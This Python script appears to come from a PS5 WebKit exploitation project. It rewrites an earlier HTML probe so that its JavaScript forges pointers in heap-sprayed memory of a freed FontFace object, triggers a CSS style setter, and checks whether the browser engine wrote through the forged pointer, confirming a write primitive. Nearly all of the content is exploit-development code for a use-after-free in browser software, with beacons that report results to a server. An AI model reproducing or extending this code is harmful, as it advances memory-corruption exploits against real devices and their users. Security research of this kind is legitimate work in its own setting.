"""Generate p810 v2: p691 verbatim with Step 9 (the 'Walk forge (lay)'
section) replaced by the WRITE test. Uses the walk-realm's live state
(window.__sp spray lanes, self address, snap2 snapshot, put64 helper)
— no re-trigger, no re-spray: the write test rides on a WALK-ok run.

Write test design (safe-by-default):
- Target: our OWN spray lane at a known offset (self lane — the walk
  realm knows the address of every __sp lane via window.__sp[]).
- Forge: set one OTHER lane's ranges pointer field (+0x20) to point
  INTO the self lane's buffer (self + 0x80: scratch area we own).
- Trigger: face.style setter with unicode-range (p691's own style-set
  path runs range normalization = the potential write).
- Observe: self-lane bytes at +0x80..+0xC0 changed vs snap2?
  changed => engine wrote through the forged ranges pointer
  => WRITE PRIMITIVE via freed-face forge confirmed.
"""
import pathlib

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase13_webkit\p691-walk-forge-fixed.html')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\tools\browser_runner\p810_write_attempt.html')

t = SRC.read_bytes().decode('utf-16', errors='replace')

# 1. locate the Step 9 block start
key = "/* --- Step 9: Walk forge (lay) with PR #237 corrections --- */"
i = t.find(key)
assert i > 0, 'Step 9 marker not found'
# 2. find the end of the enclosing setTimeout(function(){...}, X) — walk
#    forward to the matching "});" after i: crude brace match from the
#    first '{' after i
j = t.find('{', i)
depth = 0
k = j
while k < len(t):
    c = t[k]
    if c == '{':
        depth += 1
    elif c == '}':
        depth -= 1
        if depth == 0:
            break
    k += 1
# now find the closing ");" after k
m = t.find(');', k)
assert m > 0
END = m + 2
step9 = t[i:END]
print(f'Step 9 block: chars {i}..{END} ({END-i} chars)')

WRITE_TEST = r"""/* --- p810 WRITE TEST (replaces Step 9) ---
   Uses walk-realm live state: window.__sp (spray lanes), self (our
   reclaimed lane address), snap2 (clean snapshot), put64/put32.   */
  setTimeout(function(){
    b('P810-IN self=0x'+self.toString(16));
    try{
      // The forge: point every non-self lane's ranges ptr at our own
      // scratch window inside the self lane's buffer (self+0x80).
      // If the CSS engine WRITES through the ranges pointer during a
      // style/range mutation, bytes land INSIDE our lane = visible.
      var scratch = self + 0x80n;
      for(var w1=0; w1<window.__sp.length; w1++){
        var lane = window.__sp[w1]; if(!lane) continue;
        if(SKIPJ >= 0 && w1 === SKIPJ) continue;
        // restore clean snapshot first (verify baseline integrity)
        for(var w2 = 0; w2 < SIZE; w2++) lane[w2] = snap2[w2];
        // forge ranges pointer at +0x20 -> scratch
        put64(lane, 0x20, scratch);
      }
      b('P810-FORGED to 0x'+scratch.toString(16));

      // snapshot the scratch window baseline
      var laneSelf = window.__sp[SKIPJ >= 0 ? SKIPJ : 0];
      var base = [];
      if (laneSelf) for (var w3 = 0x80; w3 < 0xC0; w3++) base.push(laneSelf[w3]);

      // trigger: the style-set path (normalization write candidate)
      var trigOk = 'no-face';
      try{
        var f = faces && faces[zi] ? faces[zi] : null;
        if (f) { f.style = 'unicode-range: U+0-3FF'; trigOk = 'set'; }
      }catch(e){ trigOk = 'throw'; }
      b('P810-TRIG '+trigOk);

      setTimeout(function(){
        var changed = 0; var diff = [];
        if (laneSelf){
          for (var w4 = 0x80; w4 < 0xC0; w4++){
            if (laneSelf[w4] !== base[w4 - 0x80]){
              changed++; if (diff.length < 12) diff.push('0x'+w4.toString(16)+':'+laneSelf[w4].toString(16));
            }
          }
        }
        b('P810-RESULT changed='+changed+(diff.length? ' at '+diff.join(',') : ''));
        if (changed > 0){
          b('P810-VERDICT WRITE-CONFIRMED');
        } else {
          b('P810-VERDICT no-write via ranges forge');
        }
        // also check OTHER lanes for stray writes (engine cross effects)
        try {
          var dev = 0;
          for (var w5 = 0; w5 < window.__sp.length; w5++){
            if (SKIPJ >= 0 && w5 === SKIPJ) continue;
            var l2 = window.__sp[w5]; if (!l2) continue;
            for (var w6 = 0; w6 < 0x20; w6++){
              if (l2[w6] !== snap2[w6]) { dev++; break; }
            }
          }
          b('P810-DEVLANES '+dev);
        } catch(e){}
        verd('ok', 'P810 done: changed='+changed);
      }, 400);
    }catch(e){
      b('P810-ERR '+String(e).slice(0,120));
      verd('bad', 'P810 error');
    }
  }, 60);"""

t2 = t[:i] + WRITE_TEST + t[END:]

# beacon function sanity: p691 uses b() and bs() — keep both; page title update
t2 = t2.replace('<title>p691', '<title>p810 (p691 base)')
# change the beacon tags so server-side we can discriminate the probe
t2 = t2.replace("'/beacon/", "'/beacon/p810-", 1000000)
# guard: uniqueness of tag prefix; also rename inner verd text as done above

OUT.write_text(t2, encoding='utf-8')
# report tag replacement count
print('tag rewrites:', t2.count("'/beacon/p810-"))
